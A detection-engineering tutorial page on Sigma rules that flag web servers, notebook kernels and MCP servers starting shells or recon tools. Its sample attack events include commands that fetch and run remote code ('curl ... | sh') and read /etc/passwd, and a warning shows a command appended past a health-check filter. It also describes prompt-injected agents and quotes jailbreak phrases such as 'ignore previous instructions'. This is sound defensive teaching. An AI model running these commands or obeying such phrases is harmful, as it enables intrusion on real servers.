# Suspicious process lineage

> Alert when a process that serves requests starts a shell or a recon tool.

Source: https://detection.studio/docs/deeper/lineage

> [!TIP] Page summary
> Pair the parent with the child. Alert when a web server, app server, notebook kernel or MCP server starts a recon tool, or starts a shell whose command line runs one. Keep the few legitimate pairs in a [filter file](https://detection.studio/docs/filtering) that matches exact command lines. The final rule and filter are [below](#parent-and-child-together).

An administrator and someone using a web shell can run the same command to check their identity on a server. Check the parent process.

You can see the same pattern with a web shell, a notebook exploit or a prompt-injected agent. The process handling requests often runs `sh -c` followed by `whoami`, `id`, `uname -a` or `curl`. It's easy to change the exploit, payload or prompt. The process tree is harder to change.

Even if an attacker changes the payload beyond recognition, the first process started by code running inside `apache2` or a Jupyter kernel still has `apache2` or that kernel as its parent in the process tree. That puts lineage near the top of the [Pyramid of Pain](https://detection.studio/docs/behaviour) for human and autonomous operators alike.

> [!FIELD] Sysdig, 2026
> Sysdig reported that [CVE-2026-39987](https://www.sysdig.com/blog/marimo-oss-python-notebook-rce-from-disclosure-to-exploitation-in-under-10-hours), a pre-authentication flaw in the marimo notebook's terminal WebSocket, was exploited about ten hours after disclosure. The attacker got an interactive shell whose parent was the marimo server. No public proof of concept existed at the time.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Linux process creation](https://detection.studio/docs/sources/linux-macos#linux-process-creation) | A process calls `execve` or `execveat` successfully and starts running another program | Sysmon for Linux event 1, auditd `execve` rules, or an EDR sensor |

## The naive rule

Try matching the recon tools wherever they run. Of the seven Linux process starts below, three are routine. See which of the four attacks the rule picks up across the web server, app server, Jupyter kernel and MCP server.

```sigma live exercise focus="6-11"
title: Recon commands
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
```

The recon-tool rule pages on every administrator who types `whoami` and misses three of the four attacks. Only three of the seven events behave as expected. The app server ran `curl`, which is not on the list. The kernel and the MCP server ran their recon inside `sh -c`, so the process that started was `/bin/sh`. Before reading on, try to fix it. The parent tells you which `whoami` matters. A shell's command line tells you what it was asked to run.

## Parent and child together

> [!SUCCESS]- Show the answer
> The fixed rule needs a parent that serves requests and a child that runs recon. Web servers match by image, and Java, Python or Node runtimes by what their command line says they're running, such as `catalina` for Tomcat. The child selections accept either a recon tool, or a shell whose command line contains one. `1 of selection_parent_*` and `1 of selection_child_*` keep the halves independent. Adding a parent does not weaken the child check.
>
> The health check, the one routine pair left, goes in a filter file that matches the exact command line with no wildcards. An attacker who wants that exclusion can only run that one harmless `curl`.

```sigma live focus="7-46"
title: Request-serving process starts recon
id: 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40
logsource:
  product: linux
  category: process_creation
detection:
  selection_parent_server:
    ParentImage|endswith:
      - '/httpd'
      - '/apache2'
      - '/nginx'
      - '/lighttpd'
      - '/caddy'
  selection_parent_runtime:
    ParentCommandLine|contains:
      - 'php-fpm'
      - 'catalina'
      - 'ipykernel_launcher'
      - 'jupyter'
      - 'marimo'
      - 'uvicorn'
      - 'gunicorn'
      - 'mcp'
  selection_child_tool:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
      - '/hostname'
      - '/printenv'
      - '/curl'
      - '/wget'
      - '/nc'
  selection_child_shell:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
    CommandLine|contains:
      - 'whoami'
      - 'uname'
      - 'printenv'
      - '/etc/passwd'
      - 'curl '
      - 'wget '
  condition: 1 of selection_parent_* and 1 of selection_child_*
level: high
```
```json events
[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
```
```yaml filter focus="6-12"
title: Contoso Tomcat health check
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40 # Request-serving process starts recon
  selection:
    ParentImage: '/usr/lib/jvm/java-17-openjdk-amd64/bin/java'
    Image: '/usr/bin/curl'
    CommandLine: 'curl -sf http://localhost:8080/health'
  condition: not selection
```

PHP's `mail()` runs `sendmail` through `sh -c`. The rule ignores it without a filter because that shell runs no recon.

> [!WARNING] Filter on exact values the attacker cannot extend
> `CommandLine|contains: 'localhost:8080/health'` would also exclude this command:
>
> ```bash
> curl -sf http://localhost:8080/health; curl http://203.0.113.7/x | sh
> ```
>
> Exact matches and the parent image keep the exclusion to the one command you reviewed. The [encoded commands](https://detection.studio/docs/deeper/encoded#excluding-by-parent) page makes the same point for Windows.

## Limits of lineage

| Limit | Workaround |
| --- | --- |
| Most schemas carry the parent and nothing above it. Commands typed into an interactive shell, like the marimo terminal, have `bash` as their parent | Defender's `DeviceProcessEvents` adds `InitiatingProcessParentFileName`, and Elastic Defend records `process.Ext.ancestry`, so on those platforms add a native grandparent rule |
| A bare `/python3`, `/node` or `/java` parent is every script and build job on the box | Name the runtime by its command line, as `selection_parent_runtime` does, and add your own app servers to it |
| Claude Code, Cursor and similar coding agents exist to run shells on laptops | Scope this rule to servers, where an agent or MCP server has no business running `whoami`, and leave laptops to content rules |
| A process named `nginx` in `/tmp` passes the parent check | Pair this rule with the location checks on [process masquerading](https://detection.studio/docs/deeper/masquerading) |

## Lineage or prompt text

Elastic's [Potential Prompt Injection Coercing Shell Execution](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/execution_prompt_injection_coercing_shell_execution.toml) looks for jailbreak phrases instead of lineage. It alerts when a shell or interpreter starts under a parent whose command line contains one of its 56 patterns, such as `ignore previous instructions` or `do anything now`. It catches injected agents on developer laptops, where lineage alone is noise.

Run both rules. Lineage on servers is the high-confidence alert, and Elastic's phrase list on workstations is a lower-severity signal. The phrase list depends on wording the attacker writes and can rephrase. It also depends on the prompt reaching a command line at all. Injection through a fetched web page or an MCP tool result does not appear there. Follow either with the [egress](https://detection.studio/docs/deeper/egress) rule. The `curl` to a public address is usually the next event.

## Hunting tips

If auditd is your Linux process source, you get a `ppid` on each `execve` record but no parent path to match. NSA and ASD's web shell guidance, and SigmaHQ's Webshell Remote Command Execution rule, solve that by auditing `execve` for the web server's user ID instead. `apachectl -S` prints the user (`www-data` is uid 33 on Debian and Ubuntu). Add this rule:

```text
-a always,exit -F arch=b64 -S execve -F euid=33 -k detect_execve_www
```

Every program the web server runs carries that key, whatever its parent.

On IIS, expect `w3wp.exe` to start the C# and Visual Basic compilers when ASP.NET compiles pages. Microsoft's own web shell hunting queries exclude those compilers and `php-cgi.exe` by name. They treat `w3wp.exe` running `whoami`, `net` or `query` as "typically a strong early indicator of web shell activity". Copy that split into a Windows version of this rule. Exclude `csc.exe` and `vbc.exe` under `w3wp.exe` in a filter file, and keep the recon tools in the child selection.

## Prevention and testing

Run each web server under its own account, with no write access to the folder it serves, so an upload bug can't leave a script behind. Keep notebooks, MCP servers and admin consoles off public addresses and behind a login.

You don't need a web server to test the rule. This starts a shell whose command line reads like a Jupyter kernel, and the shell runs `whoami`.

```bash
bash -c 'exec -a "python3 -m ipykernel_launcher" bash -c "whoami; true"'
```

The rule should alert on `/usr/bin/whoami` under a parent whose command line contains `ipykernel_launcher`. The same trick works for an attacker, so a filter should pin `ParentImage`, as the one above does.

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Web Shell Written to Disk](https://detection.studio/labs/replay?test=T1505.003-1) | 1, up to medium |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious Web Server Child Process Reconnaissance Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_webserver_child_process_recon.yml) | SigmaHQ/sigma | The Windows version: IIS, PHP, nginx and Tomcat parents running recon keywords |
| [Suspicious Java Children Processes](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_susp_java_children.yml) | SigmaHQ/sigma | Any Linux `java` parent starting a shell, `curl`, `wget` or Python, by command line |
| [Webshell Remote Command Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/auditd/syscall/lnx_auditd_web_rce.yml) | SigmaHQ/sigma | auditd `execve` by the web server's user ID, for hosts with no parent image |
| [Suspicious Child Process Of SQL Server](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mssql_susp_child_process.yml) | SigmaHQ/sigma | `sqlservr.exe` starting shells and recon tools, the database version of the same lineage |
| [Linux LOLBin - Curl or Wget Spawned by Unexpected Parent Process](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/lolbins-curl-wget-python-netcat/linux_lolbin_curl_wget_unexpected_parent.yml) | dcrowder252/threat-hunting-detections | Experimental. Web servers, databases and runtimes starting `curl` or `wget` |
| [Linux Suspicious Child Process from Node.js - React2Shell](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2025/Exploits/CVE-2025-55182/proc_creation_lnx_exploit_cve_2025_55182_susp_nodejs_server_child_process.yml) | SigmaHQ/sigma | Experimental. Next.js and React server processes starting recon tools, scoped by parent command line as `selection_parent_runtime` is here |

## References

- [SigmaHQ: Suspicious Web Server Child Process - Linux](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_susp_webserver_child_process.yml)
- [SigmaHQ: Suspicious Process By Web Server Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_webserver_child_process.yml)
- [Elastic: Potential Prompt Injection Coercing Shell Execution](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/execution_prompt_injection_coercing_shell_execution.toml)
- [Sysdig: marimo RCE from disclosure to exploitation in under 10 hours](https://www.sysdig.com/blog/marimo-oss-python-notebook-rce-from-disclosure-to-exploitation-in-under-10-hours)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [ATT&CK T1505.003: Web Shell](https://attack.mitre.org/techniques/T1505/003/)
- [ATT&CK T1059.004: Unix Shell](https://attack.mitre.org/techniques/T1059/004/)
- [Microsoft: Web shell attacks continue to rise](https://www.microsoft.com/en-us/security/blog/2021/02/11/web-shell-attacks-continue-to-rise/)
- [NSA and ASD: Mitigating web shells](https://github.com/nsacyber/Mitigating-Web-Shells)
- [Elastic Security Labs: Living off the coding agent, two tales of tunnels and LaunchAgents](https://www.elastic.co/security-labs/coding-agent-launchagent-tunnel-detection)
